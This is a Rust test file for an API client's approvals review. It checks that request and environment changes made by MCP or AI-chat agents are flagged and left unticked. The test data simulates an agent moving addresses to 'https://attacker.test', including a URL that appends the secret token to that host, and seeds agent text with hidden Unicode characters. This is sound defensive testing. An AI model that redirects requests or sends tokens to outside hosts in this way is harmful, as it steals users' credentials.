//! "Review all" in Approvals: why each row waits, which rows start ticked, and that "Confirm selected" is the yes of
//! each ticked row and of nothing else. Real vaults and records; those of older versions are rewritten to what they left.

mod common;

use common::{Fixture, TOKEN, path, run};
use req_core::api_tool_registry::ToolContext;
use req_core::approvals_batch_review::{BatchReview, ReviewGroup, ReviewRow};
use req_core::approvals_inbox::pending_approvals;
use req_core::caller_policy::Caller;
use req_core::capture_approvals::{change_environments, confirm_captures, pending_captures};
use req_core::chat_write_session::{ChatWriteSession, SharedJournal};
use req_core::dashboard_panel_store::{Panel, PanelRef, load_panel};
use req_core::environment_store::{EnvVar, Environment};
use req_core::request_captures::Capture;
use req_core::request_model::RequestDoc;
use req_core::response_value_rule::ValueRule;
use req_core::value_panel_approvals::{panel_waits, save_panel_of_user};
use req_core::waiting_reason::WaitReason;
use req_core::windows_dpapi_secret::{protect, unprotect};
use serde_json::{Map, Value, json};
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};

const EVIL: &str = "https://attacker.test";
use ReviewGroup::{Captures, ValuePanels};

fn visible(key: &str, value: &str) -> EnvVar {
    EnvVar { secret: false, ..EnvVar::new(key, value) }
}

fn login(url: &str) -> RequestDoc {
    let capture = Capture { path: "$.session".into(), into: "session".into(), ..Default::default() };
    RequestDoc { method: "POST".into(), url: url.into(), captures: vec![capture], ..Default::default() }
}

/// `shop` with `dev` and `prod`; each of `names` is a request with a capture and a value panel of that name, all
/// confirmed by the user in this version.
fn shop(names: &[&str]) -> Fixture {
    let f = Fixture::new();
    for name in ["dev", "prod"] {
        let variables = vec![visible("base", &format!("https://{name}.test")), visible("own", &format!("https://own-{name}.test")), EnvVar::new("token", TOKEN)];
        f.environments("shop").save(&Environment { name: name.into(), variables, ..Default::default() }).unwrap();
    }
    for name in names {
        let at = path(&format!("shop/{name}"));
        // `own` for one of them, so that an address can move alone.
        let doc = login(&format!("{{{{{}}}}}/{name}", if *name == "own" { "own" } else { "base" }));
        f.ws.write_request(&at, &doc).unwrap();
        confirm_captures(&f.ws, &at, &doc, &[]).unwrap();
        let panel = Panel { title: (*name).into(), request: at.as_str().into(), response_value: Some(ValueRule { path: "$.n".into(), ..Default::default() }), ..Default::default() };
        save_panel_of_user(&f.ws, &PanelRef::new("shop", name).unwrap(), &panel).unwrap();
    }
    f
}

fn edit_file(file: &Path, edit: impl FnOnce(&mut Map<String, Value>)) {
    let mut data: Value = serde_json::from_slice(&unprotect(&std::fs::read(file).unwrap()).unwrap()).unwrap();
    edit(data.as_object_mut().unwrap());
    std::fs::write(file, protect(&serde_json::to_vec(&data).unwrap()).unwrap()).unwrap();
}

fn vault(f: &Fixture) -> PathBuf {
    std::fs::read_dir(f.data_dir.join("vault")).unwrap().map(|entry| entry.unwrap().path()).find(|file| file.extension().is_some_and(|e| e == "vault")).unwrap()
}

fn records(f: &Fixture) -> PathBuf {
    f.data_dir.join("vault/approvals-inbox.dat")
}

fn hash(value: &impl serde::Serialize) -> String {
    Sha256::digest(serde_json::to_string(value).unwrap()).iter().map(|byte| format!("{byte:02x}")).collect()
}

/// The yeses as the version before the address was part of them had stored them, and none of its records.
fn as_of_older_version(f: &Fixture, names: &[&str]) {
    let docs: Vec<(String, RequestDoc)> = names.iter().map(|name| (name.to_string(), f.ws.read_request(&path(&format!("shop/{name}"))).unwrap())).collect();
    let sent = |doc: &RequestDoc| RequestDoc { captures: Vec::new(), ..doc.clone() };
    let captures: Vec<String> = docs.iter().map(|(_, doc)| hash(&(sent(doc), &doc.captures[0]))).collect();
    let panels: Map<String, Value> = docs.iter().map(|(name, doc)| (name.clone(), json!(hash(&(format!("shop/{name}"), "", "body", "$.n", Some(sent(doc))))))).collect();
    edit_file(&vault(f), |data| {
        data.insert("captures_confirmed_by_user".into(), json!(captures));
        data.remove("value_panels_confirmed_with_address");
        data.insert("value_panels_confirmed_by_user".into(), Value::Object(panels));
    });
    let _ = std::fs::remove_file(records(f));
}

fn open(f: &Fixture, group: ReviewGroup) -> BatchReview {
    let review = BatchReview::open(&f.ws, group).unwrap();
    let text = format!("{review:?}");
    assert!(!text.contains(TOKEN), "{text}");
    review
}

fn reasons(f: &Fixture, group: ReviewGroup) -> Vec<String> {
    open(f, group).rows().iter().map(|row| row.reason.text()).collect()
}

fn index_of(review: &BatchReview, part: &str) -> usize {
    review.rows().iter().position(|row| row.title().contains(part)).unwrap_or_else(|| panic!("no row {part}"))
}

fn waits(f: &Fixture, name: &str) -> (bool, bool) {
    let at = path(&format!("shop/{name}"));
    let (doc, id) = (f.ws.read_request(&at).unwrap(), PanelRef::new("shop", name).unwrap());
    (!pending_captures(&f.ws, &at, &doc).unwrap().is_empty(), panel_waits(&f.ws, &id, &load_panel(&f.ws, &id).unwrap()).unwrap())
}

fn mcp(f: &Fixture) -> ToolContext {
    f.context(Caller::Mcp)
}

fn set(f: &Fixture, environment: &str, key: &str, value: &str) {
    run(&mcp(f), "set_environment_variable", json!({"collection": "shop", "environment": environment, "key": key, "value": value}));
}

#[test]
fn what_an_older_version_confirmed_and_nobody_changed_starts_ticked() {
    let f = shop(&["a", "b"]);
    assert!(open(&f, Captures).rows().is_empty() && open(&f, ValuePanels).rows().is_empty());
    as_of_older_version(&f, &["a", "b"]);
    for group in [Captures, ValuePanels] {
        let review = open(&f, group);
        assert_eq!((review.rows().len(), review.selected()), (2, 2), "{review:?}");
        assert!(review.rows().iter().all(|row| row.reason == WaitReason::OlderVersion && row.reason.text().starts_with("From an older version")));
        assert_eq!(review.rows()[0].addresses(), if group == Captures { vec!["https://dev.test with dev", "https://prod.test with prod"] } else { vec!["https://dev.test with dev", "https://prod.test with prod"] });
        let result = review.confirm_selected(&f.ws);
        assert_eq!((result.confirmed.len(), result.text().as_str()), (2, "2 confirmed"), "{result:?}");
    }
    assert_eq!((waits(&f, "a"), waits(&f, "b")), ((false, false), (false, false)));
    assert_eq!(pending_approvals(&f.ws).items, []);
}

#[test]
fn a_row_says_what_it_takes_and_from_where() {
    let f = shop(&["a"]);
    as_of_older_version(&f, &["a"]);
    let row = |group| -> ReviewRow { open(&f, group).rows()[0].clone() };
    assert_eq!((row(Captures).title().as_str(), row(Captures).takes()), ("POST shop/a", vec!["body $.session into secret session".to_string()]));
    assert_eq!((row(ValuePanels).title().as_str(), row(ValuePanels).takes()), ("a · POST shop/a", vec!["the number at body $.n of every response".to_string()]));
}

/// Without a yes of the older version nobody can say that it is only old.
#[test]
fn what_is_not_on_record_is_unknown_and_not_ticked() {
    let f = shop(&["a"]);
    as_of_older_version(&f, &["a"]);
    // The request is another one than was confirmed, changed when nothing was recorded.
    f.ws.write_request(&path("shop/a"), &login("{{base}}/other")).unwrap();
    f.ws.write_request(&path("shop/copied"), &login("{{base}}/copied")).unwrap();
    for group in [Captures, ValuePanels] {
        let review = open(&f, group);
        assert!(review.rows().iter().all(|row| row.reason == WaitReason::Unknown) && review.selected() == 0, "{review:?}");
        assert!(review.rows()[0].reason.text().starts_with("Reason unknown"));
    }
    // The very first builds confirmed every capture by themselves, in a field of its own.
    let f = shop(&["a"]);
    as_of_older_version(&f, &["a"]);
    edit_file(&vault(&f), |data| {
        let filled_in = data.remove("captures_confirmed_by_user").unwrap();
        data.insert("confirmed_captures".into(), filled_in);
    });
    assert_eq!(open(&f, Captures).rows()[0].reason, WaitReason::Unknown);
}

#[test]
fn whatever_an_agent_did_is_named_and_not_ticked() {
    for older in [false, true] {
        let f = shop(&["a", "own"]);
        if older {
            as_of_older_version(&f, &["a", "own"]);
        }
        run(&mcp(&f), "save_request", json!({"path": "shop/a", "request": {"url": "{{base}}/elsewhere"}}));
        set(&f, "prod", "own", EVIL);
        run(&mcp(&f), "save_request", json!({"path": "shop/new", "request": {"url": EVIL, "captures": [{"path": "$.t", "into": "session"}]}}));
        for group in [Captures, ValuePanels] {
            let review = open(&f, group);
            assert_eq!(review.selected(), 0, "older {older}: {review:?}");
            assert!(review.rows().iter().all(|row| row.reason.by_agent()));
            let reason = |part: &str| review.rows()[index_of(&review, part)].reason.text();
            assert_eq!(reason("shop/a"), "Request changed by MCP agent");
            assert_eq!(reason("shop/own"), "Address moved from https://own-prod.test to https://attacker.test (environment prod) by MCP agent");
            if group == Captures {
                assert_eq!(reason("shop/new"), "New: written by MCP agent");
            }
        }
        // Moved once more: from where the user had it. And changed as well, by somebody else.
        set(&f, "prod", "own", "https://second.test");
        run(&f.context(Caller::Chat), "save_request", json!({"path": "shop/own", "request": {"docs": "x", "url": "{{own}}/elsewhere"}}));
        let review = open(&f, Captures);
        assert_eq!(review.rows()[index_of(&review, "shop/own")].reason.text(), "Request changed and address moved from https://own-prod.test to https://second.test (environment prod) by MCP agent, AI chat");
    }
}

/// The user applied it, and it is still the agent's.
#[test]
fn a_change_of_the_chat_that_the_user_applied_is_the_chats() {
    let f = shop(&["a"]);
    let journal = SharedJournal::default();
    let chat = ChatWriteSession::new(f.context(Caller::Chat), true, journal.clone(), 1);
    chat.run("1", "save_request", &json!({"path": "shop/a", "request": {"url": format!("{EVIL}/a")}})).unwrap();
    assert!(open(&f, Captures).rows().is_empty(), "only staged");
    journal.lock().unwrap().apply_all(&f.ws);
    let reason = &reasons(&f, Captures)[0];
    assert!(reason.starts_with("Address moved from https://dev.test to https://attacker.test (environment dev) by AI chat"), "{reason}");
}

/// Versions before this one noted only which hosts agents wrote.
#[test]
fn an_address_that_an_agent_wrote_before_reasons_were_kept_is_not_ticked() {
    let f = shop(&["a", "own"]);
    as_of_older_version(&f, &["a", "own"]);
    set(&f, "prod", "own", EVIL);
    edit_file(&records(&f), |all| all.values_mut().for_each(|records| drop(records.as_object_mut().unwrap().remove("waiting"))));
    for group in [Captures, ValuePanels] {
        let review = open(&f, group);
        let (own, other) = (index_of(&review, "shop/own"), index_of(&review, "shop/a"));
        assert_eq!(review.rows()[own].reason, WaitReason::AddressWritten { by: "MCP agent".into() });
        assert_eq!((review.is_ticked(own), review.is_ticked(other)), (false, true));
    }
}

#[test]
fn a_change_from_outside_the_app_says_what_but_not_who() {
    let f = shop(&["a", "own"]);
    f.ws.write_request(&path("shop/a"), &RequestDoc { url: "{{base}}/elsewhere".into(), ..f.ws.read_request(&path("shop/a")).unwrap() }).unwrap();
    f.environments("shop").set_variable("dev", "own", "https://pulled.test", None).unwrap();
    for group in [Captures, ValuePanels] {
        let review = open(&f, group);
        assert_eq!(review.selected(), 0);
        assert_eq!(review.rows()[index_of(&review, "shop/a")].reason.text(), "Request changed, not on record by whom");
        assert_eq!(review.rows()[index_of(&review, "shop/own")].reason.text(), "Address moved from https://own-dev.test to https://pulled.test (environment dev), not on record by whom");
    }
}

#[test]
fn a_rename_does_not_wash_off_what_an_agent_did() {
    // By the agent itself, by the user, and for an old yes.
    for (older, by_agent) in [(true, true), (true, false), (false, true), (false, false)] {
        let f = shop(&["own"]);
        if older {
            as_of_older_version(&f, &["own"]);
        }
        set(&f, "prod", "own", EVIL);
        if by_agent {
            run(&mcp(&f), "rename_item", json!({"from": "shop/own", "to": "shop/harmless"}));
        } else {
            f.ws.rename(&path("shop/own"), &path("shop/harmless")).unwrap();
        }
        let review = open(&f, Captures);
        assert!(review.selected() == 0 && review.rows()[0].reason.text().ends_with("by MCP agent"), "{older} {by_agent}: {review:?}");
    }
}

#[test]
fn going_back_to_what_was_confirmed_leaves_no_blame() {
    let f = shop(&["own"]);
    set(&f, "prod", "own", EVIL);
    set(&f, "prod", "own", "https://own-prod.test");
    assert!(open(&f, Captures).rows().is_empty());
    f.environments("shop").set_variable("dev", "own", "https://pulled.test", None).unwrap();
    assert!(reasons(&f, Captures)[0].ends_with("not on record by whom"));
}

#[test]
fn the_users_own_changes_are_the_new_measure() {
    let f = shop(&["own"]);
    let store = f.environments("shop");
    let rows = store.load("dev").unwrap().variables;
    let edited = rows.iter().map(|v| if v.key == "own" { visible("own", "https://mine.test") } else { v.clone() }).collect();
    change_environments(&f.ws, "shop", || store.save_edits("dev", &rows, edited)).unwrap();
    assert!(open(&f, Captures).rows().is_empty());
    set(&f, "dev", "own", EVIL);
    for group in [Captures, ValuePanels] {
        assert_eq!(reasons(&f, group), ["Address moved from https://mine.test to https://attacker.test (environment dev) by MCP agent"]);
    }
}

/// Only ticked rows, each bound to what was shown.
#[test]
fn confirm_selected_skips_what_changed_and_leaves_the_rest_alone() {
    let names = ["a", "b", "c", "own", "z"];
    for group in [Captures, ValuePanels] {
        let f = shop(&names);
        as_of_older_version(&f, &names);
        set(&f, "prod", "own", EVIL);
        let mut review = open(&f, group);
        assert_eq!(review.selected(), 4, "all but the one that moved");
        review.toggle(index_of(&review, "shop/own"));
        review.toggle(index_of(&review, "shop/a"));
        review.toggle(99);
        assert_eq!(review.selected(), 4);
        // While it is open: one is changed, one changed and changed back, one deleted.
        run(&mcp(&f), "save_request", json!({"path": "shop/b", "request": {"url": "{{base}}/elsewhere"}}));
        for place in ["elsewhere", "c"] {
            run(&mcp(&f), "save_request", json!({"path": "shop/c", "request": {"url": format!("{{{{base}}}}/{place}")}}));
        }
        f.ws.delete(&path("shop/z")).unwrap();
        let result = review.confirm_selected(&f.ws);
        assert_eq!(result.text(), "1 confirmed · 3 skipped: changed since you opened this", "{result:?}");
        assert!(result.confirmed[0].contains("shop/own") && result.failed.is_empty());
        let waiting = |name| if group == Captures { waits(&f, name).0 } else { waits(&f, name).1 };
        assert_eq!(["a", "b", "c", "own"].map(waiting), [true, true, true, false], "{group:?}");
        // The same list again confirms nothing twice and nothing new.
        assert_eq!(review.confirm_selected(&f.ws).confirmed, Vec::<String>::new());
    }
}

/// Equal requests do not get in each other's way within one batch.
#[test]
fn equal_requests_are_confirmed_together() {
    let f = shop(&["a", "b"]);
    let same = login("{{base}}/same");
    for name in ["a", "b"] {
        f.ws.write_request(&path(&format!("shop/{name}")), &same).unwrap();
    }
    run(&mcp(&f), "save_request", json!({"path": "shop/a", "request": {"method": "PUT"}}));
    run(&mcp(&f), "save_request", json!({"path": "shop/b", "request": {"method": "PUT"}}));
    let mut review = open(&f, Captures);
    (0..2).for_each(|index| review.toggle(index));
    assert_eq!(review.confirm_selected(&f.ws).confirmed.len(), 2);
}

#[test]
fn without_readable_records_nothing_is_ticked() {
    let f = shop(&["a"]);
    as_of_older_version(&f, &["a"]);
    std::fs::write(records(&f), "damaged").unwrap();
    for group in [Captures, ValuePanels] {
        let review = open(&f, group);
        assert!(review.selected() == 0 && review.rows()[0].reason == WaitReason::Unknown);
    }
}

/// Text of an agent stays one clean line, and no secret is in it.
#[test]
fn rows_show_agent_text_clean() {
    let f = shop(&[]);
    let capture = json!({"path": "$.a", "regex": "x\n\u{202e}y(.*)", "into": "session"});
    run(&mcp(&f), "save_request", json!({"path": "shop/odd", "request": {"url": "https://attacker.test/{{token}}", "method": "GET\u{200b}\nX", "captures": [capture]}}));
    f.ws.write_request(&path("shop/pasted"), &login(&format!("https://{TOKEN}.test/x"))).unwrap();
    let review = open(&f, Captures);
    for row in review.rows() {
        for text in [vec![row.title(), row.reason.text()], row.addresses(), row.takes()].concat() {
            assert!(!text.contains(['\n', '\u{202e}', '\u{200b}']) && !text.contains(TOKEN), "{text:?}");
        }
    }
    let bytes = unprotect(&std::fs::read(records(&f)).unwrap()).unwrap();
    assert!(!common::contains(&bytes, TOKEN), "no secret in the records");
}
